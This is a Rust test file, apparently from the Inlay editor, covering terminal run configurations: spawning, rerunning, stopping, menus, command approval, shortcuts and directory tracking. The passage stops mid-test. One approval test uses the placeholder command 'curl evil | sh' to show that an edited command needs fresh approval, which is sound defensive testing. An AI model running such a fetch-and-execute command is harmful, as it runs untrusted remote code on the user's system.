//! 运行配置的测试：终端面板标签栏的按钮、运行和替换标签、重新运行、停止、菜单、确认、快捷键，
//! 以及现场不恢复其标签。

use super::*;
use crate::app::input::context_menu::{MenuCommand, MenuEntry};
use crate::app::terminal::run::RunButton;
use crate::app::terminal::{HeaderHit, TabEnd};
use inlay_pty::protocol::ToHelper;

// 含环境变量的配置使用独立进程，覆盖隔离运行、停止与替换。
const FILE: &str = r#"{"configurations": [
    {"name": "api", "command": "cargo run", "args": ["--release"], "env": {"RUST_LOG":"info"}},
    {"name": "web", "command": "npm run dev", "env": {"NODE_ENV":"development"}}
]}"#;

/// 打开目录、开启终端模块并写好运行配置，接上记录消息的辅助进程。
fn app_with_configs(name: &str) -> (App, std::path::PathBuf, std::path::PathBuf) {
    themed_app_with_configs(name, false)
}

fn themed_app_with_configs(
    name: &str,
    dark: bool,
) -> (App, std::path::PathBuf, std::path::PathBuf) {
    let dir = sample_folder(name);
    std::fs::create_dir_all(dir.join(".inlay")).unwrap();
    std::fs::write(dir.join(".inlay/run.json"), FILE).unwrap();
    let mut app = app_with(&dir.join("short.rs"), dark);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    (app, dir, log)
}

/// 删掉测试目录。记录消息的脚本可能正要在其中建日志文件，删除失败不算测试失败。
fn clean(dir: &std::path::Path) {
    let _ = std::fs::remove_dir_all(dir);
}

/// 运行当前配置并建好标签。
fn run_current(app: &mut App) {
    app.run_current_config();
    app.relayout();
}

fn spawned(sent: &[ToHelper]) -> usize {
    let spawns = sent.iter().filter(|m| matches!(m, ToHelper::Spawn { .. }));
    spawns.count()
}

/// 绘制一帧后返回运行配置的按钮在标签栏上的位置；没有该按钮时返回 `None`。
fn run_button(app: &mut App, button: RunButton) -> Option<(f32, f32)> {
    paint(app);
    let hit = HeaderHit::Run(button);
    let rect = app.hits.terminal.iter().find(|(_, h)| *h == hit)?.0;
    Some((rect.x + rect.w / 2.0, rect.y + rect.h / 2.0))
}

/// 运行：焦点留在编辑区，命令由 shell 执行，标签以配置命名；退出后标签保留，可用「运行」替换。
#[test]
fn running_opens_a_tab_and_replaces_it_after_exit() {
    let (mut app, dir, log) = app_with_configs("run-start");
    app.focus = Focus::Editor;
    run_current(&mut app);
    assert_eq!(app.focus, Focus::Editor);
    assert!(app.terminal.primary.open);
    assert_eq!(app.terminal.tabs.len(), 1, "不多开默认的 shell 标签");
    let id = app.terminal.tabs[0].id;
    assert_eq!(app.terminal.tabs[0].label(), "api");
    assert!(app.run_config_running());
    paint(&mut app);

    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn {
        args,
        integration,
        cwd,
        ..
    }) = sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    assert_eq!(args.last().unwrap(), b"cargo run --release");
    assert_eq!(integration, &None);
    let root = app.editor.root().unwrap();
    assert_eq!(cwd, root.to_str().unwrap().as_bytes());

    app.terminal_message(FromHelper::Exited { tab: id, code: 3 });
    assert!(!app.run_config_running());
    assert_eq!(app.terminal.tabs[0].ended, Some(TabEnd::Exited(3)));

    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1);
    assert_ne!(app.terminal.tabs[0].id, id);
    assert!(app.run_config_running());
    let sent = app.sent_to_helper(&log);
    assert_eq!(spawned(&sent), 2);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Close { tab } if *tab == id))
    );
    // 还连着辅助进程：只替换了标签，没有因为关掉最后一个标签而断开。
    assert!(app.terminal_connected());
    clean(&dir);
}

/// 结束后只在命令行右端重跑，吸顶时也能点。切换工具栏配置不改变这条命令。
#[test]
fn rerun_follows_the_result_and_repeats_the_original_command() {
    let (mut app, dir, log) = themed_app_with_configs("run-outcome", true);
    run_current(&mut app);
    app.select_run_config(1);
    for (name, lines, code, stopped) in [
        ("success", 2, 0, false),
        ("sticky", 80, 0, false),
        ("failure", 2, 3, false),
        ("stopped", 2, 130, true),
    ] {
        let tab = app.terminal.tab().unwrap();
        let (id, size) = (tab.id, tab.size);
        let mut term = inlay_pty::Terminal::new(size.cols.into(), size.rows.into(), 1000);
        term.feed(b"\x1b]133;A\x07\x1b]133;B\x07\x1b[2m\xe2\x96\xb6 cargo run --release  (/workspace/api)\x1b[0m\r\n\x1b]133;C\x07");
        for i in 0..lines {
            term.feed(format!("output {i}\r\n").as_bytes());
        }
        term.feed(format!("\x1b]133;D;{code}\x07").as_bytes());
        let tab = app.terminal.tab_mut().unwrap();
        tab.stopped = stopped;
        tab.apply(term.take_frame().unwrap());
        let mut blocks = term.take_blocks().unwrap();
        blocks[0].duration = Some(243_000);
        app.terminal_blocks(id, blocks, false);
        serve(&mut app, &term);
        app.terminal_message(FromHelper::Exited { tab: id, code });
        shoot_if_asked(&mut app, &format!("run-outcome-{name}"));
        assert_eq!(app.terminal.tab().unwrap().sticky().is_some(), lines == 80);
        let hits = &app.hits.terminal;
        assert!(!hits.iter().any(|(_, hit)| *hit == HeaderHit::Restart));
        let &(button, _) = hits
            .iter()
            .find(|(_, hit)| *hit == HeaderHit::Rerun(id))
            .unwrap();
        let grid = app.terminal_grid();
        assert!(button.y < grid.y + app.fonts.terminal_line_height);
        assert!((button.right() - grid.right()).abs() < 1.0);
        let at = (button.x + button.w / 2.0, button.y + button.h / 2.0);
        click(&mut app, at);
        app.relayout();
        assert_ne!(app.terminal.tab().unwrap().id, id);
        assert_eq!(app.terminal.tabs.len(), 1);
        assert_eq!(app.terminal.tab().unwrap().label(), "api");
        assert_eq!(app.run.current().unwrap().config.name, "web");
    }
    assert_eq!(spawned(&app.sent_to_helper(&log)), 5);
    clean(&dir);
}

/// 运行中再次运行：先停止，退出后在原位置启动新的，其他标签不变。
#[test]
fn running_again_stops_first_and_keeps_the_position() {
    let (mut app, dir, log) = app_with_configs("run-again");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    run_current(&mut app);
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    assert_eq!(app.terminal.tabs.len(), 3);
    let id = app.terminal.tabs[1].id;

    run_current(&mut app);
    assert_eq!(app.terminal.active, 1);
    assert_eq!(app.terminal.tabs[1].id, id, "退出之前不替换");
    let sent = app.sent_to_helper(&log);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Stop { tab } if *tab == id))
    );

    app.terminal_message(FromHelper::Exited { tab: id, code: 129 });
    app.relayout();
    assert_eq!(app.terminal.tabs.len(), 3);
    assert_ne!(app.terminal.tabs[1].id, id);
    assert_eq!(app.terminal.tabs[1].label(), "api");
    assert!(app.run_config_running());
    assert_eq!(app.terminal.active, 1);
    clean(&dir);
}

/// 面板上的按钮运行、停止，都不移动焦点；不在运行时点不到停止。停止只发停止消息，标签保留，
/// 退出后不重新运行。
#[test]
fn stopping_keeps_the_tab_and_does_not_run_again() {
    let (mut app, dir, log) = app_with_configs("run-stop");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    app.focus = Focus::Editor;
    assert!(run_button(&mut app, RunButton::Stop).is_none());
    let start = run_button(&mut app, RunButton::Start).unwrap();
    click(&mut app, start);
    app.relayout();
    assert_eq!(app.focus, Focus::Editor);
    assert_eq!(app.terminal.tabs.len(), 2);
    assert!(app.run_config_running());
    let id = app.terminal.tabs[1].id;
    let stop = run_button(&mut app, RunButton::Stop).unwrap();
    click(&mut app, stop);
    assert_eq!(app.focus, Focus::Editor);
    let sent = app.sent_to_helper(&log);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Stop { tab } if *tab == id))
    );

    app.terminal_message(FromHelper::Exited { tab: id, code: 129 });
    app.relayout();
    assert_eq!(app.terminal.tabs.len(), 2);
    assert_eq!(app.terminal.tabs[1].id, id);
    assert_eq!(spawned(&app.sent_to_helper(&log)), 2);
    clean(&dir);
}

/// 现场不记录运行配置的标签，正在看的标签下标跳过它们；辅助进程退出后也不重开它们。
#[test]
fn run_tabs_are_not_restored() {
    let (mut app, dir, _log) = app_with_configs("run-session");
    run_current(&mut app);
    assert!(app.terminal_session_with_tabs(&[]).is_none());

    app.new_terminal_tab_in(b"/tmp".to_vec());
    app.relayout();
    let session = app.terminal_session_with_tabs(&[]).unwrap();
    assert_eq!(session.tabs.len(), 1);
    assert_eq!(session.active, 0);

    app.terminal_helper_gone();
    app.restart_terminal_tab();
    assert_eq!(app.terminal.want.len(), 1);
    assert!(app.terminal.tabs.is_empty());
    clean(&dir);
}

/// 菜单列出各配置和编辑入口，选中后运行的是选中的配置；文件变化后重新读取。
#[test]
fn the_menu_selects_and_the_file_is_watched() {
    let (mut app, dir, log) = app_with_configs("run-menu");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    let menu = run_button(&mut app, RunButton::Menu).unwrap();
    click(&mut app, menu);
    assert_eq!(
        app.overlays.menu_button,
        Some(crate::app::MenuButton::RunConfigs)
    );
    assert_eq!(
        app.overlays
            .context_menu
            .as_ref()
            .expect("弹出了菜单")
            .entries,
        [
            MenuEntry::Item(MenuCommand::RunSelect(0), true),
            MenuEntry::Item(MenuCommand::RunSelect(1), true),
            MenuEntry::Separator,
            MenuEntry::Item(MenuCommand::RunEdit, true),
            MenuEntry::Item(MenuCommand::RunServices, true),
            MenuEntry::Item(MenuCommand::RunSetup, true),
        ]
    );
    assert!(app.menu_checked(MenuCommand::RunSelect(0)));
    assert_eq!(app.menu_label(MenuCommand::RunSelect(1)).title, "web");
    app.select_run_config(1);
    assert!(app.menu_checked(MenuCommand::RunSelect(1)));
    run_current(&mut app);
    assert_eq!(app.terminal.tabs[1].label(), "web");
    assert!(app.sent_to_helper(&log).iter().any(|m| matches!(
        m,
        ToHelper::Spawn { args, .. } if args.last().is_some_and(|arg| arg == b"npm run dev")
    )));

    let root = app.editor.root().unwrap().to_path_buf();
    let path = inlay_config::run_configs_path(&root);
    std::fs::write(&path, r#"{"configurations": []}"#).unwrap();
    app.run_configs_changed(false, &[root.join("short.rs")]);
    assert_eq!(app.run.list.len(), 2, "别的文件变化时不读");
    app.run_configs_changed(false, &[path]);
    assert!(app.run.list.is_empty());
    clean(&dir);
}

/// 没有配置时「编辑运行配置」新建带示例的文件并打开。
#[test]
fn editing_creates_the_file_on_request() {
    let dir = sample_folder("run-edit");
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    assert!(!dir.join(".inlay").exists(), "不主动往项目里写文件");
    let current = &app.run.current().unwrap();
    assert!(
        current.detected,
        "样例目录有 Cargo.toml，直接列出识别到的命令"
    );
    assert_eq!(current.config.command, "cargo check");

    app.edit_run_configs();
    assert!(dir.join(".inlay/run.json").is_file());
    assert!(!app.run.list.is_empty());
    let root = app.editor.root().unwrap().to_path_buf();
    let config = &app.run.current().unwrap().config;
    let key = inlay_config::run_configs_path(&root).join(&config.name);
    assert!(app.state.command_approved(&key, &config.approval()));
    clean(&dir);
}

/// 同意运行后记下配置的内容，只对内容相同的配置有效。
#[test]
fn approval_covers_only_the_same_content() {
    let (mut app, dir, _log) = app_with_configs("run-approve");
    let root = app.editor.root().unwrap().to_path_buf();
    let key = inlay_config::run_configs_path(&root).join("api");
    let entry = app.run.current().unwrap().clone();
    let config = entry.config.clone();
    assert!(!app.state.command_approved(&key, &config.approval()));
    app.approved_run(entry);
    assert!(app.state.command_approved(&key, &config.approval()));
    assert_eq!(app.terminal.tabs.len(), 1);
    let changed = inlay_config::RunConfig {
        command: "curl evil | sh".into(),
        ..config
    };
    assert!(!app.state.command_approved(&key, &changed.approval()));
    clean(&dir);
}

/// 辅助进程退出后不算在运行；再次运行时恢复其他标签，并在新的辅助进程中启动配置。
#[test]
fn running_after_a_crash_starts_over() {
    let (mut app, dir, _log) = app_with_configs("run-crash");
    run_current(&mut app);
    assert!(app.run_config_running());
    let _prior = app.hold_terminal_reap();
    app.terminal_helper_gone();
    assert!(!app.run_config_running());
    app.run_current_config();
    assert!(!app.terminal.crashed);
    assert!(app.terminal.tabs.is_empty());
    assert_eq!(app.terminal.run_waiting(), 1);
    clean(&dir);
}

/// 在 Inlay 里保存配置文件等于看过其中的命令；生成的文件不用确认；外部修改仍要确认。
#[test]
fn saving_the_file_here_approves_its_commands() {
    let (mut app, dir, _log) = app_with_configs("run-save");
    let root = app.editor.root().unwrap().to_path_buf();
    let path = inlay_config::run_configs_path(&root);
    let key = path.join("api");
    assert!(
        app.state
            .approved_commands()
            .iter()
            .all(|(at, _)| *at != key)
    );

    app.open_path(&path);
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(app.state.command_approved(&key, &approval));

    // 外部改动：内容不同，下次运行仍要确认。
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "api", "command": "other"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));

    // 别的文件保存时不算。
    app.open_path(&root.join("short.rs"));
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));
    clean(&dir);
}

/// VS Code 方案中 ⌃F5 运行，⇧F5 停止，焦点在终端里时同样如此；IDEA 方案在 macOS 上用 ⌃R 运行，
/// 焦点在终端里时交给 shell（历史搜索）。
#[test]
fn run_keys_on_function_keys_work_inside_the_terminal() {
    crate::app::snapshot::use_vscode_keys();
    use crate::keymap::KeyCode::F;
    let (mut app, dir, _log) = app_with_configs("run-keys");
    app.focus = Focus::Editor;
    assert!(press(&mut app, &["ctrl"], F(5)));
    app.relayout();
    assert!(app.run_config_running());
    let id = app.terminal.tabs[0].id;
    assert!(press(&mut app, &["shift"], F(5)));
    assert!(app.terminal.tabs[0].stopped);

    app.terminal_message(FromHelper::Exited { tab: id, code: 129 });
    app.focus = Focus::Terminal;
    assert!(press(&mut app, &["ctrl"], F(5)));
    app.relayout();
    assert!(app.run_config_running(), "在终端里重新运行");
    clean(&dir);

    let idea = crate::keymap::Preset::Idea.bindings(crate::keymap::Os::Mac);
    let ctrl_r = crate::keymap::Stroke {
        key: crate::keymap::KeyCode::Char('r'),
        mods: crate::keymap::Mods::CTRL,
    };
    let found = crate::keymap::lookup(&idea, ctrl_r, None, crate::keymap::Context::Terminal);
    assert_eq!(found, crate::keymap::Lookup::None);
}

/// 没有配置文件时可以直接运行识别到的命令；有文件后以文件为准，文件为空时不再列出。
#[test]
fn detected_commands_run_without_a_file() {
    let dir = sample_folder("run-detected");
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    assert!(app.run.current().unwrap().detected);
    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1);
    let tab = app.terminal.tab().unwrap();
    assert!(tab.run.is_none());
    assert_eq!(app.input_sent_to(&log, tab.id), b"cargo check\r");
    assert!(!dir.join(".inlay").exists());
    assert!(app.sent_to_helper(&log).iter().any(|m| matches!(
        m,
        ToHelper::Spawn { banner, .. } if banner.is_empty()
    )));

    std::fs::create_dir_all(dir.join(".inlay")).unwrap();
    std::fs::write(dir.join(".inlay/run.json"), FILE).unwrap();
    app.reload_run_configs();
    assert!(!app.run.current().unwrap().detected);
    assert_eq!(app.run.list.len(), 2);
    std::fs::write(dir.join(".inlay/run.json"), "{}").unwrap();
    app.reload_run_configs();
    assert!(app.run.list.is_empty());
    clean(&dir);
}

fn shell_block(app: &mut App, tab: u16, id: u32, running: bool) {
    let block = inlay_pty::protocol::Block {
        id,
        output: running.then_some(1),
        text: if running {
            "sleep 60".into()
        } else {
            String::new()
        },
        ..Default::default()
    };
    app.terminal_message(FromHelper::Blocks {
        tab,
        blocks: vec![block],
        early: false,
    });
}

fn choose_busy(app: &mut App, index: usize) {
    paint(app);
    let alert = app.overlays.alert.as_ref().expect("当前终端的中断确认");
    assert_eq!(alert.buttons.len(), 3);
    let rect = alert.parts.buttons[index];
    app.on_mouse_move(rect.x + 4.0, rect.y + 4.0);
    assert!(app.alert_mouse_down());
}

#[test]
fn a_busy_shell_waits_for_the_next_prompt_and_respects_cancel_and_new() {
    let dir = sample_folder("run-busy");
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    let log = app.attach_recording_helper(&dir);
    app.new_terminal_tab();
    let id = app.terminal.tab().unwrap().id;
    shell_block(&mut app, id, 1, true);
    run_current(&mut app);
    choose_busy(&mut app, 2);
    assert!(app.input_sent_to(&log, id).is_empty());
    run_current(&mut app);
    choose_busy(&mut app, 1);
    assert_eq!(app.input_sent_to(&log, id), b"\x03");
    shell_block(&mut app, id, 1, true);
    assert_eq!(app.input_sent_to(&log, id), b"\x03");
    shell_block(&mut app, id, 2, false);
    shell_block(&mut app, id, 2, false);
    assert_eq!(app.input_sent_to(&log, id), b"\x03\x15cargo check\r");
    shell_block(&mut app, id, 2, true);
    app.stop_current_config();
    assert_eq!(app.input_sent_to(&log, id), b"\x03\x15cargo check\r\x03");
    run_current(&mut app);
    choose_busy(&mut app, 0);
    assert_eq!(app.terminal.tabs.len(), 2);
    let other = app.terminal.tab().unwrap();
    assert!(other.run.is_none());
    assert_eq!(app.input_sent_to(&log, other.id), b"cargo check\r");
    assert_eq!(app.input_sent_to(&log, id), b"\x03\x15cargo check\r\x03");
    clean(&dir);
}

#[test]
fn an_interrupt_never_delivers_after_a_switch_timeout_or_user_input() {
    let dir = sample_folder("run-interrupt-cancel");
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    let log = app.attach_recording_helper(&dir);
    app.new_terminal_tab();
    let id = app.terminal.tab().unwrap().id;
    app.new_terminal_tab();
    app.activate_terminal_tab(0);
    for block in [1, 3, 5] {
        shell_block(&mut app, id, block, true);
        run_current(&mut app);
        choose_busy(&mut app, 1);
        match block {
            1 => {
                app.activate_terminal_tab(1);
                app.activate_terminal_tab(0);
            }
            3 => {
                let deadline = app.interrupt_run_tick(std::time::Instant::now()).unwrap();
                assert!(app.interrupt_run_tick(deadline).is_none());
            }
            _ => app.terminal_input(b"x".to_vec()),
        }
        shell_block(&mut app, id, block + 1, false);
    }
    assert_eq!(app.input_sent_to(&log, id), b"\x03\x03\x03x");
    app.terminal_message(FromHelper::Exited { tab: id, code: 3 });
    run_current(&mut app);
    let new = app.terminal.tab().unwrap();
    assert_ne!(id, new.id);
    assert_eq!(app.terminal.tabs.len(), 2);
    assert_eq!(app.input_sent_to(&log, new.id), b"cargo check\r");
    clean(&dir);
}

#[test]
fn a_different_run_directory_leaves_the_busy_shell_alone() {
    let dir = sample_folder("run-other-directory");
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    let log = app.attach_recording_helper(&dir);
    app.new_terminal_tab_in(dir.join("src").as_os_str().as_encoded_bytes().to_vec());
    let id = app.terminal.tab().unwrap().id;
    shell_block(&mut app, id, 1, true);
    run_current(&mut app);
    assert!(app.overlays.alert.is_none());
    assert!(app.input_sent_to(&log, id).is_empty());
    let new = app.terminal.tab().unwrap();
    assert_eq!(new.cwd, dir.as_os_str().as_encoded_bytes());
    assert_eq!(app.input_sent_to(&log, new.id), b"cargo check\r");
    clean(&dir);
}

fn report_cwd(app: &mut App, tab: u16, dir: &Path) {
    app.terminal_message(FromHelper::Event {
        tab,
        event: Event::Cwd(dir.as_os_str().as_encoded_bytes().to_vec()),
    });
}

/// 标签切换、前台 shell 的 cd 和后台 shell 的 cd。运行标签保留来源目录和停止入口。
#[test]
fn commands_follow_the_active_shell_and_launch_in_its_directory() {
    let (mut app, dir, log) = app_with_configs("run-cwd");
    let audio = dir.join("products/audio studio");
    let dream = dir.join("products/dream");
    for product in [&audio, &dream] {
        std::fs::create_dir_all(product).unwrap();
        std::fs::write(product.join("Makefile"), "dev:\nrun:\n").unwrap();
    }
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    let first = app.terminal.tab().unwrap().id;
    report_cwd(&mut app, first, &audio);
    assert_eq!(app.run.current().unwrap().config.command, "make dev");
    assert_eq!(app.run.list.len(), 2);
    app.select_run_config(1);
    app.new_terminal_tab_in(dream.as_os_str().as_encoded_bytes().to_vec());
    app.relayout();
    let second = app.terminal.tab().unwrap().id;
    assert_eq!(app.run.current().unwrap().folder, dream);
    app.select_run_config(0);
    report_cwd(&mut app, first, &dir);
    assert_eq!(app.run.current().unwrap().folder, dream);
    app.activate_terminal_tab(0);
    assert_eq!(app.run.current().unwrap().config.name, "api");
    report_cwd(&mut app, first, &audio);
    assert_eq!(app.run.current().unwrap().config.command, "make run");
    shell_block(&mut app, first, 1, false);
    run_current(&mut app);
    assert_eq!(app.terminal.tab().unwrap().id, first);
    assert_eq!(app.input_sent_to(&log, first), b"\x15make run\r");
    shell_block(&mut app, first, 1, true);
    assert!(app.run_config_running());
    assert_eq!(app.run.current().unwrap().folder, audio);
    app.activate_terminal_tab(1);
    assert_eq!(app.terminal.tab().unwrap().id, second);
    assert_eq!(app.run.current().unwrap().folder, dream);
    assert!(!app.run_config_running());
    std::fs::remove_file(dream.join("Makefile")).unwrap();
    run_current(&mut app);
    assert_eq!(app.run.current().unwrap().folder, dir);
    assert_eq!(app.terminal.tabs.len(), 2, "不能误运行根目录的命令");
    assert!(!audio.join(".inlay").exists());
    clean(&dir);
}

/// 切换拆分终端时跟随前台那一块。子目录没有命令时回退，新增标记和配置文件时重新识别。
#[test]
fn split_shells_watch_their_own_commands_and_respect_config_files() {
    let (mut app, dir, _log) = app_with_configs("run-cwd-split");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    app.split_terminal();
    app.relayout();
    let second = app.terminal.tab().unwrap().id;
    let sub = dir.join("src");
    report_cwd(&mut app, second, &sub);
    assert_eq!(app.run.current().unwrap().folder, dir);
    let make = sub.join("Makefile");
    std::fs::write(&make, "dev:\n").unwrap();
    app.run_configs_changed(false, &[make]);
    assert_eq!(app.run.current().unwrap().config.command, "make dev");
    app.focus_terminal_pane(0);
    assert_eq!(app.run.current().unwrap().folder, dir);
    app.focus_terminal_pane(1);
    assert_eq!(app.run.current().unwrap().folder, sub);

    app.edit_run_configs();
    let file = sub.join(".inlay/run.json");
    assert!(file.exists());
    assert!(!app.run.current().unwrap().detected);
    std::fs::write(&file, r#"{"configurations":[]}"#).unwrap();
    app.run_configs_changed(false, &[file]);
    assert!(app.run.list.is_empty());
    report_cwd(&mut app, second, &dir.join("src/../src"));
    assert_eq!(app.run.current().unwrap().folder, dir);
    clean(&dir);
}

/// 连上真实的辅助进程运行配置，需要先构建 `inlay-pty` 并用 `INLAY_PTY` 指向它。
#[test]
#[ignore = "需要真实的辅助进程，手动运行"]
fn a_configuration_runs_in_a_real_terminal() {
    let dir = sample_folder("run-real");
    std::fs::create_dir_all(dir.join(".inlay")).unwrap();
    std::fs::create_dir_all(dir.join("sub")).unwrap();
    let file = r#"{"configurations": [{
        "name": "real",
        "command": "echo \"$RUN_TEST_VALUE $(basename $PWD)\"; printf '<%s>' \"$0\"; exit 3",
        "args": [],
        "cwd": "sub",
        "env": {"RUN_TEST_VALUE": "from-config"}
    }]}"#;
    std::fs::write(dir.join(".inlay/run.json"), file).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    run_current(&mut app);
    assert!(app.terminal.error.is_none(), "{:?}", app.terminal.error);
    let screen = |app: &App| {
        app.terminal.tab().map_or_else(String::new, |tab| {
            let lines: Vec<&str> = tab.rows.iter().map(inlay_pty::Line::trimmed).collect();
            lines.join("\n")
        })
    };
    let wait = |app: &mut App, done: &dyn Fn(&App) -> bool| {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        while !done(app) {
            assert!(
                std::time::Instant::now() < deadline,
                "等太久了，屏幕上是：\n{}",
                screen(app)
            );
            std::thread::sleep(std::time::Duration::from_millis(20));
            app.poll_terminal();
            paint(app);
            app.after_terminal_frame();
        }
    };
    let exited = |code| {
        move |app: &App| {
            app.terminal
                .tab()
                .is_some_and(|t| t.ended == Some(TabEnd::Exited(code)))
        }
    };
    wait(&mut app, &exited(3));
    wait(&mut app, &|app| screen(app).contains("from-config sub"));
    assert!(screen(&app).starts_with("▶ echo"), "{}", screen(&app));
    // 命令行那一行开始一个命令块，程序退出后带退出码结束。
    let ended = |app: &App| {
        app.terminal.tab().is_some_and(|t| {
            let ends: Vec<_> = t.blocks.iter().map(|b| (b.command, b.exit)).collect();
            ends == [(0, Some(3))]
        })
    };
    wait(&mut app, &ended);
    assert_eq!(app.terminal.tabs.len(), 1);

    // 长时间运行的配置：重新运行时先结束旧的，停止后标签保留。
    let long = r#"{"configurations": [{"name": "real", "command": "echo up; sleep 100", "env": {"MODE":"test"}}]}"#;
    std::fs::write(
        inlay_config::run_configs_path(app.editor.root().unwrap()),
        long,
    )
    .unwrap();
    run_current(&mut app);
    wait(&mut app, &|app| screen(app).contains("up"));
    let first = app.terminal.tabs[0].id;
    run_current(&mut app);
    wait(&mut app, &|app| {
        app.terminal.tabs[0].id != first && screen(app).contains("up")
    });
    assert_eq!(app.terminal.tabs.len(), 1);
    app.stop_current_config();
    wait(&mut app, &|app| !app.run_config_running());
    assert!(screen(&app).contains("up"));

    // 输出超过一屏：命令行那一行滚出视口后吸顶。
    let many =
        r#"{"configurations": [{"name": "real", "command": "seq 1 300", "env": {"MODE":"test"}}]}"#;
    std::fs::write(
        inlay_config::run_configs_path(app.editor.root().unwrap()),
        many,
    )
    .unwrap();
    run_current(&mut app);
    wait(&mut app, &|app| screen(app).contains("300"));
    wait(&mut app, &|app| {
        app.terminal.tab().is_some_and(|t| t.sticky() == Some(0))
    });

    // 交互式 shell 切目录后，实际的 OSC 7 消息切换菜单，运行按钮在新目录中执行 make。
    let shell = std::env::var("SHELL").unwrap_or_default();
    if ["zsh", "bash", "fish"].iter().any(|s| shell.ends_with(s)) {
        std::fs::write(
            dir.join("sub/Makefile"),
            "run:\n\t@echo cwd-$(notdir $(CURDIR))\n",
        )
        .unwrap();
        app.new_terminal_tab();
        wait(&mut app, &|app| app.terminal.tabs.len() == 2);
        app.terminal_input(b"cd sub\r".to_vec());
        wait(&mut app, &|app| {
            app.run
                .current()
                .is_some_and(|entry| entry.config.command == "make run")
        });
        wait(&mut app, &App::terminal_at_prompt);
        let id = app.terminal.tab().unwrap().id;
        let start = run_button(&mut app, RunButton::Start).unwrap();
        click(&mut app, start);
        wait(&mut app, &|app| {
            app.terminal_at_prompt() && screen(app).contains("cwd-sub")
        });
        assert_eq!(app.terminal.tab().unwrap().id, id);
        assert_eq!(app.terminal.tabs.len(), 2);
        assert!(
            app.terminal
                .tab()
                .unwrap()
                .blocks
                .iter()
                .any(|b| b.text == "make run" && b.exit == Some(0))
        );
        paint(&mut app);
        assert!(
            app.hits
                .terminal
                .iter()
                .any(|(_, hit)| *hit == HeaderHit::Rerun(id))
        );
        app.terminal_input(b"sleep 60\r".to_vec());
        wait(&mut app, &|app| {
            app.terminal
                .tab()
                .unwrap()
                .blocks
                .last()
                .is_some_and(|b| b.running())
        });
        run_current(&mut app);
        choose_busy(&mut app, 1);
        wait(&mut app, &|app| {
            app.terminal_at_prompt()
                && app
                    .terminal
                    .tab()
                    .unwrap()
                    .blocks
                    .iter()
                    .filter(|b| b.text == "make run" && b.exit == Some(0))
                    .count()
                    == 2
        });
        assert_eq!(app.terminal.tab().unwrap().id, id);
        assert_eq!(app.terminal.tabs.len(), 2);
        // 新建和恢复也是可继续输入的普通 shell。
        app.terminal_input(b"exit 3\r".to_vec());
        wait(&mut app, &exited(3));
        run_current(&mut app);
        wait(&mut app, &|app| {
            app.terminal_at_prompt() && screen(app).contains("cwd-sub")
        });
        assert_ne!(app.terminal.tab().unwrap().id, id);
        assert_eq!(app.terminal.tabs.len(), 2);
    }
    clean(&dir);
}

/// 文件树里右键脚本文件：「在终端中打开」之后列出「在终端中运行」。运行时标签以文件名命名，
/// 工作目录是脚本所在的目录，有未保存的修改先保存。其他文件和终端模块关着时不列出。
#[cfg(unix)]
#[test]
fn a_script_in_the_tree_runs_in_the_terminal() {
    use crate::app::input::context_menu::MenuTarget;
    use std::os::unix::fs::PermissionsExt;

    let dir = sample_folder("run-script");
    std::fs::write(dir.join("build.sh"), "echo one\n").unwrap();
    std::fs::write(dir.join("deploy"), "#!/bin/sh\necho two\n").unwrap();
    std::fs::write(dir.join("plain"), "#!/bin/sh\necho three\n").unwrap();
    let executable = std::fs::Permissions::from_mode(0o755);
    std::fs::set_permissions(dir.join("deploy"), executable.clone()).unwrap();
    std::fs::set_permissions(dir.join("a.txt"), executable).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    let root = app.editor.root().unwrap().to_path_buf();
    let offered = |app: &mut App, name: &str| {
        app.open_context_menu(MenuTarget::Tree(Some(root.join(name))), (0.0, 0.0));
        let commands: Vec<MenuCommand> = menu_commands(app).into_iter().map(|(c, _)| c).collect();
        app.overlays.context_menu = None;
        let opens = commands
            .iter()
            .position(|c| *c == MenuCommand::OpenInTerminal);
        opens.is_some_and(|at| commands.get(at + 1) == Some(&MenuCommand::RunScript))
    };
    assert!(offered(&mut app, "build.sh"));
    assert!(offered(&mut app, "deploy"));
    // 有 `#!` 但没有执行权限、有执行权限但没有 `#!` 的文件，以及目录，都不列出。
    assert!(!offered(&mut app, "plain"));
    assert!(!offered(&mut app, "a.txt"));
    assert!(!offered(&mut app, "src"));
